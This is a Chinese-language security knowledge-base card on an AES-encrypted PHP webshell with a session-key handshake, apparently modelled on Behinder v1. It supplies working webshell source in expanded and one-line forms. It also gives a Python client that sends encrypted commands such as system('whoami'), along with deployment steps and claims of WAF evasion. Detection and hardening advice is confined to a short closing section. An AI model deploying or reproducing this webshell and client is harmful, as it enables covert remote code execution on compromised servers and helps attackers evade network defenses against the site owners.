---
id: web-php-rce-encrypted-webshell-session-key-aes-variable-function
title: 会话随机密钥 + AES 加密的 PHP 一句话木马：GET 握手换 key，POST 加密串 openssl_decrypt 后按 func|param 做可变函数调用
type: scenario
domain: web
path: web/php/rce
technique: session-key-aes-encrypted-php-webshell-variable-function
tags:
- php
- webshell
- rce
- aes
- session
- waf-bypass
- encrypted-traffic
- variable-function
- openssl
- php-input
- behinder
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:36:20+08:00'
  notes: 已对照原文与截图核对：服务端 PHP 代码（GET pass 握手生成 substr(md5(uniqid(rand())),16) 写入 ['k'] 并输出；POST php://input 经 openssl_decrypt 用 AES128 解密后 explode('|') 做可变函数调用）与原文逐行一致；压缩版两段代码一致；握手流程图与常规 eval 马被 reset/加密马连接成功的截图一致。原文未贴 PHP 端与客户端加密代码，卡中 Python 加密按 PHP openssl_decrypt 默认参数推得并在卡内注明。未实机复现。
url: /docs/web/php/rce/web-php-rce-encrypted-webshell-session-key-aes-variable-function/
draft: false
kb_aliases:
- 动态二进制加密一句话木马
- 动态密钥 AES 加密 PHP 一句话木马
- 会话密钥握手 webshell
- func|param 可变函数一句话
- openssl_decrypt php://input 一句话
- 冰蝎 v1 PHP 马
- 加密二进制流一句话木马
---

## 一句话结论

PHP 一句话木马用「会话随机密钥 + AES 加密载荷」替代明文 `eval($_POST[...])`：带 `?pass` 的 GET 握手请求让服务端 `$_SESSION['k'] = substr(md5(uniqid(rand())),16)` 并把 16 字节随机 key 打印回客户端；之后客户端把 `函数名|参数字符串`（如 `assert|eval("phpinfo();")`）用该 key 经 AES 加密后作为 POST 请求体（`php://input`）发来，服务端 `openssl_decrypt(..., "AES128", $_SESSION['k'])` → `explode('|')` → 可变函数 `$func($params)`（或 `call_user_func($b[0],$b[1])`）执行。流量里没有明文命令和 `eval`/`assert` 关键字，用以绕过流量型 WAF/防火墙对常规一句话木马的检测与阻断。

## 原理

- **为什么这样变**：PHP 没有编译成二进制类文件的中间环节，改走可写 PHP 源代码再经「可变函数」分发——变量名后加圆括号 `$func($params)`，PHP 会寻找与变量值同名的函数并执行。
- **握手换密钥**：`isset($_GET['pass'])` 时生成随机 key `substr(md5(uniqid(rand())), 16)`（16 字符）写入 `$_SESSION['k']` 并 `print $key` 返回；客户端保存 key 与 `PHPSESSID` Cookie。
- **加密载荷**：后续请求体是 AES 加密串（`openssl_decrypt` 默认 options=0：输入为 base64，`AES128` 即 AES-128-CBC、零 IV），解密得到字符串 `func|params`，`explode('|')` 得 `$arr[0]=func`、`$arr[1]=params`，再用 `$func($params)` 调用；也写成 `call_user_func($b[0],$b[1])`。
- **压缩一行**：
  `<?php session_start();isset($_GET['pass'])?print $_SESSION['k']=substr(md5(uniqid(rand())),16):($b=explode('|',openssl_decrypt(file_get_contents("php://input"), "AES128", $_SESSION['k'])))&$b[0]($b[1]);?>`
  （或把 `$b[0]($b[1])` 换成 `call_user_func($b[0],$b[1])`）。
- **客户端 payload 约定**：PHP 版 payload 直接是 PHP 源代码，形如 `assert|eval(Payload)`；模板文件里写 `function main(cmd){ echo system(cmd); }`，客户端在发送前自动追加 `$cmd="whoami";` 与 `main($cmd);`（`getParamedPhp` 逻辑）再加密。
- **绕过效果**：原文对比演示——上传常规 `<?php @eval($_POST['caidao']);?>` 用菜刀连接被防御系统直接 reset（“与服务器的连接被重置”），换成这个 AES 加密马后用配套客户端连接成功并可管理目标（读到 PHP 5.6.36 等基本信息）。

## 触发条件

- 已有一个可写入/上传 PHP 文件的落点（本手法是投放后的流量层规避）。
- PHP 启用 session 扩展（默认），客户端能保持 `PHPSESSID` Cookie。
- PHP 有 openssl 扩展（`openssl_decrypt` 可用）。
- 防御方只靠明文 webshell 特征做流量检测/阻断（针对“流量型防护系统”）。
- 攻击者能在本地复刻同样的 AES 加密（配合专用客户端或脚本）。

## 利用步骤

1. 把加密一句话写入/上传到目标站（任意 PHP 文件名）。
2. GET `shell.php?pass=1`（保存 Cookie）→ 响应体为 16 字节随机 key，同时下发 `PHPSESSID`。
3. 用该 key 对明文 `assert|eval("phpinfo();")` 做 AES 加密（按 openssl_decrypt 默认 options 的等价形式：AES-128-CBC 零 IV、PKCS7、结果 base64），作为 POST body 发送并带 `PHPSESSID` Cookie。
4. 服务端解密 → `explode('|')` → 调 `assert("eval(\"phpinfo();\")")`，回显执行结果。
5. 后续命令用「模板 payload 参数化」封装：`function main(cmd){ echo system(cmd); } main('whoami');`，客户端自动拼参数并每次重新加密发送。

## PoC

服务端（原文扩写版）：

```php
<?php
session_start();
if (isset($_GET['pass']))
{
    $key = substr(md5(uniqid(rand())), 16);
    $_SESSION['k'] = $key;
    print $key;
}
else
{
    $key = $_SESSION['k'];
    $decrptContent = openssl_decrypt(file_get_contents("php://input"), "AES128", $key);
    $arr = explode('|', $decrptContent);
    $func = $arr[0];
    $params = $arr[1];
    $func($params);
}
?>
```

压缩版：

```php
<?php session_start();isset($_GET['pass'])?print $_SESSION['k']=substr(md5(uniqid(rand())),16):($b=explode('|',openssl_decrypt(file_get_contents("php://input"), "AES128", $_SESSION['k'])))&call_user_func($b[0],$b[1]);?>
```

客户端复现（按 PHP `openssl_decrypt($data, "AES128", $key)` 默认参数等价的 Python 写法；原文未贴 PHP 端加密代码）：

```python
import base64, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def enc(plain: str, key: str) -> str:
    c = AES.new(key.encode(), AES.MODE_CBC, b'\x00' * 16)
    return base64.b64encode(c.encrypt(pad(plain.encode(), 16))).decode()

s = requests.Session()
key = s.get("http://target/shell.php?pass=1").text.strip()   # 16 字节 key，同时拿到 PHPSESSID
body = enc('assert|eval("phpinfo();");', key)
print(s.post("http://target/shell.php", data=body).text)

# 命令执行：模板 function main(cmd){echo system(cmd);} main('whoami');
print(s.post("http://target/shell.php", data=enc("assert|eval(\"echo system('whoami');\");", key)).text)
```

说明：若目标的 `openssl_decrypt` 调用另有 options（如 `OPENSSL_RAW_DATA`）或带 IV，需按其参数调整加密侧；`AES128` 在 OpenSSL/PHP 中是 AES-128-CBC 的别名。

## 变体与关联

- **同类会话型加密马**：[[web-php-rce-webshell-session-token-xor-csrf-header]]（Token 头握手 + X-CSRF-TOKEN 异或 + base64 PHP 代码 eval）、[[web-php-rce-godzilla-aes-session-webshell-disguise]]（哥斯拉一阶段 payload 入 session + AES-128-ECB + 登录表单伪装）、[[web-php-rce-php-webshell-aes-ecb-fake-waf-page-disguise]]（固定 AES-128-ECB 常量 + 变量函数分发 + 假 WAF 页）。
- **冰蝎默认马与免杀**：[[web-php-rce-behinder-strrev-enphp-encoder-scanner-bypass]]（固定 key `e45e329feb5d925b` 的冰蝎默认 PHP 马 + 混淆免杀）。
- **函数名/调用混淆**：[[web-php-rce-webshell-xor-encoded-function-name]]、[[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]]。
- **边界**：本马依赖 `$_SESSION` 保存 key —— 目标禁用 session 或客户端不能保持 Cookie（每次请求新会话）时握手失效；AES 加密只掩盖流量，静态查杀仍可能命中 `openssl_decrypt`/`$func($params)`/`file_get_contents("php://input")` 组合，需要再加混淆；`uniqid(rand())` 随机源较弱但不影响此手法的流量规避点。
- **同系列**：该思路的 Java / .NET / 客户端版本为同系列其他文章内容，本卡只收 PHP 服务端手法。

## 检测与防御

- 流量侧：同一会话先 GET 出一个 16 字节随机串、随后 POST 请求体为 base64 或高熵密文、无常规参数名——按会话建基线关联这类「握手-密文」两段式请求；对 `php://input` 大段高熵 body 告警。
- 主机侧：Web 目录中出现 `session_start()` + `openssl_decrypt(file_get_contents("php://input")` + `explode('|')` + 可变函数 `$func($params)` 组合的文件是高可疑 webshell；RASP 在 `eval`/`assert`/可变函数调用处拦截。
- 防御：上传目录禁止脚本执行；写文件接口做白名单与内容检测；WAF 对明文一句话之外还应结合行为/会话关联检测；禁用不必要的 `assert` 等执行类函数。
